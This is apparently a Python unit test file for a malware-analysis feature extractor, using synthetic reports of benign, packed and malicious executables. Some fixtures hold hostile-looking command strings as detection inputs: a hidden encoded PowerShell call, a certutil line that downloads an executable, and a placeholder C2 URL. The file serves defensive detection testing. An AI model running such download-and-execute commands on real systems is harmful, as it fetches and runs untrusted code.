"""
Unit tests for feature_engineering.py (Phase 4).

Tests use synthetic analysis-report fixtures shaped exactly like the
dicts `OutputFormatter.format()` / `MalwareAnalysisPipeline.run()`
produce, so they run instantly with no real binaries and no I/O.

Coverage:
  - Clean Windows installer profile (signed, no dangerous APIs)
  - Legitimate application / game / utility (unsigned but benign)
  - Open-source tool (networking + filesystem APIs, still benign)
  - Malware sample (injection + persistence + C2 + YARA hit)
  - Packed malware (high-entropy sections, packer section names)
  - Unsigned executable (no certificate, mixed signal)
  - Structural robustness: empty / missing sections never raise
"""

from __future__ import annotations

import os
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from feature_engineering import FeatureExtractor, attach_features, extract_features


# ── Fixture builders ────────────────────────────────────────────────────────

def _base_report(**overrides) -> dict:
    report = {
        "file_info": {
            "name": "sample.exe",
            "size": 204800,
            "path": "C:\\samples\\sample.exe",
            "type": "PE32 executable",
            "entropy": 5.5,
            "is_pe": True,
            "hashes": {"md5": "a" * 32, "sha1": "b" * 40, "sha256": "c" * 64},
        },
        "static_analysis": {
            "apis": [],
            "strings": [],
            "ips": [],
            "ip_status": "No IP addresses identified in static analysis",
            "ip_metadata": {},
            "ipv6": [],
            "domains": [],
            "domains_analysis": [],
            "urls": [],
            "emails": [],
            "registry_keys": [],
            "win_paths": [],
            "unix_paths": [],
            "embedded_hashes": {},
            "bitcoin_addresses": [],
            "ethereum_addresses": [],
            "powershell_commands": [],
            "suspicious_endpoints": [],
            "user_agents": [],
            "yara_matches": [],
            "yara_scan_meta": {"match_count": 0},
            "string_analysis": {
                "total": 0, "obfuscated_ratio": 0.0, "likely_obfuscated": False,
                "truncated": False, "base64_candidates": [], "has_embedded_pe": False,
            },
            "network_risk_summary": {},
        },
        "pe_analysis": {
            "entry_point": {"decimal": 4096, "hex": "0x1000"},
            "image_base": {"decimal": 4194304, "hex": "0x400000"},
            "sections": [
                {
                    "name": ".text", "virtual_address": {"decimal": 4096, "hex": "0x1000"},
                    "virtual_size": 8192, "raw_size": 8192, "entropy": 5.9,
                    "packed_suspicion": False, "executable": True, "writable": False,
                    "readable": True, "is_wx": False, "is_packer_name": False,
                    "virt_raw_ratio": 1.0, "large_virtual": False,
                },
            ],
            "imports": [],
            "suspicious_indicators": [],
            "suspicious_indicators_tiered": {"critical": [], "dangerous": [], "all": []},
            "has_critical_apis": False,
            "has_dangerous_apis": False,
            "is_dotnet": False,
            "metadata": {"section_count": 1, "is_dotnet": False},
        },
        "threat_intel": {
            "score": 5, "classification": "BENIGN / LOW RISK", "flags": [],
            "context": {"identity": {"publisher_trusted": False}},
            "trust_decision": {"tier": "tier3_neutral", "score_cap": 40},
        },
        "mitre_attack": {"techniques": [], "technique_count": 0},
    }
    report.update(overrides)
    return report


def _with_apis(report: dict, apis: list) -> dict:
    report["pe_analysis"]["imports"] = apis
    report["static_analysis"]["apis"] = apis
    return report


# ── Tests ────────────────────────────────────────────────────────────────────

class TestCleanInstaller:
    def test_signed_installer_is_low_signal(self):
        report = _base_report()
        report["pe_analysis"]["signature"] = {
            "is_signed": True, "signature_valid": True, "publisher": "Contoso Inc",
        }
        report["threat_intel"]["context"]["identity"]["publisher_trusted"] = True
        report["threat_intel"]["trust_decision"]["tier"] = "tier1_verified"

        feats = extract_features(report)

        assert feats["digitally_signed"] is True
        assert feats["trusted_publisher"] is True
        assert feats["unknown_vendor"] is False
        assert feats["possible_trojan"] is False
        assert feats["possible_rat"] is False
        assert feats["packed"] is False


class TestLegitimateUtility:
    def test_unsigned_but_benign_utility(self):
        report = _base_report()
        report = _with_apis(report, [
            "kernel32:CreateFileW", "kernel32:ReadFile", "kernel32:WriteFile",
            "kernel32:CloseHandle",
        ])
        feats = extract_features(report)

        assert feats["uses_filesystem_apis"] is True
        assert feats["uses_process_injection_apis"] is False
        assert feats["possible_ransomware"] is False
        assert feats["possible_rat"] is False


class TestOpenSourceTool:
    def test_networking_tool_not_flagged_as_rat_without_injection(self):
        report = _base_report()
        report = _with_apis(report, [
            "wininet:InternetOpenA", "wininet:InternetConnectA", "ws2_32:socket",
            "ws2_32:connect", "kernel32:CreateFileW",
        ])
        feats = extract_features(report)

        assert feats["uses_networking_apis"] is True
        # No injection/persistence APIs present -> should not look like a RAT
        assert feats["possible_rat"] is False


class TestMalwareSample:
    def test_injection_persistence_c2_flags_as_suspicious(self):
        report = _base_report()
        report = _with_apis(report, [
            "kernel32:VirtualAllocEx", "kernel32:WriteProcessMemory",
            "kernel32:CreateRemoteThread", "advapi32:RegSetValueExA",
            "advapi32:OpenSCManagerA", "ws2_32:connect", "ws2_32:socket",
        ])
        report["static_analysis"]["domains"] = ["evil-c2.example"]
        report["static_analysis"]["urls"] = ["http://evil-c2.example/gate.php"]
        report["static_analysis"]["yara_matches"] = [
            {
                "rule_name": "RAT_Njrat_generic", "namespace": "default",
                "tags": ["rat"], "meta": {}, "severity": "high",
                "strings_matched": [], "match_count": 1,
            }
        ]
        feats = extract_features(report)

        assert feats["uses_process_injection_apis"] is True
        assert feats["uses_persistence_apis"] is True
        assert feats["uses_networking_apis"] is True
        assert feats["rat_rule_matched"] is True
        assert feats["high_rule_matched"] is True
        assert feats["possible_rat"] is True
        assert feats["suspicious_family_match"] is True


class TestPackedMalware:
    def test_high_entropy_packer_section_detected(self):
        report = _base_report()
        report["pe_analysis"]["sections"] = [
            {
                "name": "UPX0", "virtual_address": {"decimal": 4096, "hex": "0x1000"},
                "virtual_size": 40960, "raw_size": 4096, "entropy": 7.85,
                "packed_suspicion": True, "executable": True, "writable": True,
                "readable": True, "is_wx": True, "is_packer_name": True,
                "virt_raw_ratio": 10.0, "large_virtual": True,
            },
        ]
        feats = extract_features(report)

        assert feats["packed"] is True
        assert feats["high_entropy_sections"] == 1
        assert feats["has_wx_section"] is True
        assert feats["suspicious_sections"] is True
        assert feats["high_entropy"] is True


class TestUnsignedExecutable:
    def test_unsigned_no_certificate_present(self):
        report = _base_report()
        # No "signature" key at all -- mirrors current PEParser output
        feats = extract_features(report)

        assert feats["certificate_present"] is False
        assert feats["digitally_signed"] is False
        assert feats["trusted_publisher"] is False


class TestStringFeatures:
    def test_powershell_and_lolbin_detection(self):
        report = _base_report()
        report["static_analysis"]["strings"] = [
            "powershell.exe -nop -w hidden -enc SGVsbG8gV29ybGQhIFRoaXMgaXMgYSB0ZXN0",
            "cmd.exe /c whoami",
            "certutil.exe -urlcache -split -f http://example.com/a.exe",
            "regular benign string",
        ]
        feats = extract_features(report)

        assert feats["has_powershell"] is True
        assert feats["has_encoded_commands"] is True
        assert feats["has_cmd_usage"] is True
        assert feats["has_certutil"] is True
        assert feats["has_lolbins"] is True
        assert feats["lolbin_count"] >= 1


class TestIOCFeatures:
    def test_public_private_ip_split_and_wallets(self):
        report = _base_report()
        report["static_analysis"]["ips"] = ["8.8.8.8", "192.168.1.5", "10.0.0.4"]
        report["static_analysis"]["bitcoin_addresses"] = ["1BoatSLRHtKNngkdXEeobR76b53LETtpyT"]
        feats = extract_features(report)

        assert feats["public_ip_count"] == 1
        assert feats["private_ip_count"] == 2
        assert feats["has_wallet_address"] is True
        assert feats["bitcoin_address_count"] == 1


class TestRobustness:
    def test_empty_report_never_raises(self):
        feats = extract_features({})
        assert isinstance(feats, dict)
        assert feats["import_count"] == 0
        assert feats["packed"] is False

    def test_malformed_sections_are_ignored_safely(self):
        report = _base_report()
        report["pe_analysis"]["sections"] = [None, "not-a-dict", {"entropy": "nan-ish"}]
        feats = extract_features(report)
        assert isinstance(feats, dict)

    def test_attach_features_only_adds_features_key(self):
        report = _base_report()
        before_keys = set(report.keys())
        attach_features(report)
        after_keys = set(report.keys())

        assert after_keys - before_keys == {"features"}
        # every existing section is untouched
        assert report["file_info"]["name"] == "sample.exe"

    def test_flat_output_only(self):
        report = _base_report()
        report = _with_apis(report, ["kernel32:VirtualAllocEx"])
        feats = extract_features(report)
        for key, value in feats.items():
            assert isinstance(value, (bool, int, float, str)), (
                f"Feature '{key}' is not flat: {type(value)}"
            )


class TestExtractorReusability:
    def test_extractor_instance_can_be_reused(self):
        report = _base_report()
        extractor = FeatureExtractor(report)
        first = extractor.extract()
        second = extractor.extract()
        assert first == second
